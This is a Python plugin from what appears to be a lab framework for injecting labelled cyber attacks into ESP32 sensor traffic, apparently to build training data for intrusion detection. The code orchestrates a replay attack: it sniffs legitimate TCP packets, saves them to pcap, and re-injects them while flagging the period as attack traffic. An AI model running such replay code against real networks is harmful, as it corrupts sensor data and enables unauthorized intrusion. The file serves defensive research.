"""
=============================================================================
 replay.py
 Layer-2 Replay Attack plugin for the Cyber Attack Injection Framework.
=============================================================================
 Phases:
   1. Passively sniff N legitimate ESP32 TCP packets.
   2. Store them in memory (and optionally write to .pcap).
   3. Wait for a configurable delay (so normal windows are collected first).
   4. Write "ReplayAttack" to the shared label file (IPC).
   5. Replay captured packets bit-for-bit.
   6. Restore label to "Normal" (guaranteed via try/finally).
=============================================================================
"""
import time

from core.base_attack import Attack


class ReplayAttack(Attack):
    """
    Replay attack: captures legitimate sensor packets and re-injects them
    to simulate stale/historical data injection.

    Impact on cyber features:
      - duplicate_packet_count  ↑ (same seq numbers replayed)
      - is_out_of_order_count   ↑ (old seq numbers arrive late)
      - sequence_number_gap     ↑
      - burst_intensity         ↑ (many packets arrive quickly)
      - crc_failure_count        0 (CRC is intact — stealth aspect)
    """

    def execute(self) -> None:
        self.logger.info("=" * 60)
        self.logger.info("REPLAY ATTACK — Phase 1: Capture")
        self.logger.info("=" * 60)

        capture_count      = self.config_manager.get("replay", {}).get("capture_count", 5)
        replay_count       = self.config_manager.get("replay", {}).get("replay_count", 10)
        delay_before_replay = self.config_manager.get("replay", {}).get("delay_before_replay", 30)
        replay_interval_ms = self.config_manager.get("replay", {}).get("replay_interval_ms", 500)

        # --- Phase 1-3: Capture ---
        captured_packets = self.packet_capture.capture(count=capture_count)
        if not captured_packets:
            self.logger.error("No packets captured. Aborting Replay Attack.")
            return

        self.packet_capture.save_pcap(filename=f"replay_base_{int(time.time())}.pcap")
        self.logger.info(f"Captured {len(captured_packets)} packets. "
                         f"Waiting {delay_before_replay}s before replay...")
        time.sleep(delay_before_replay)

        # --- Phase 4-5: Label + Replay ---
        self._write_label("ReplayAttack")
        try:
            self.logger.info(f"REPLAY ATTACK — Phase 2: Replaying {len(captured_packets)} "
                             f"packets × {replay_count} iterations @ {replay_interval_ms}ms interval")
            self.packet_sender.replay_packets(
                packets=captured_packets,
                count=replay_count,
                interval_ms=replay_interval_ms,
            )
            self.logger.info("REPLAY ATTACK — Finished ✓")
        finally:
            # Always restore Normal label, even if replay crashes
            self._clear_label()
            self.logger.info("[Label IPC] Label restored to 'Normal'")

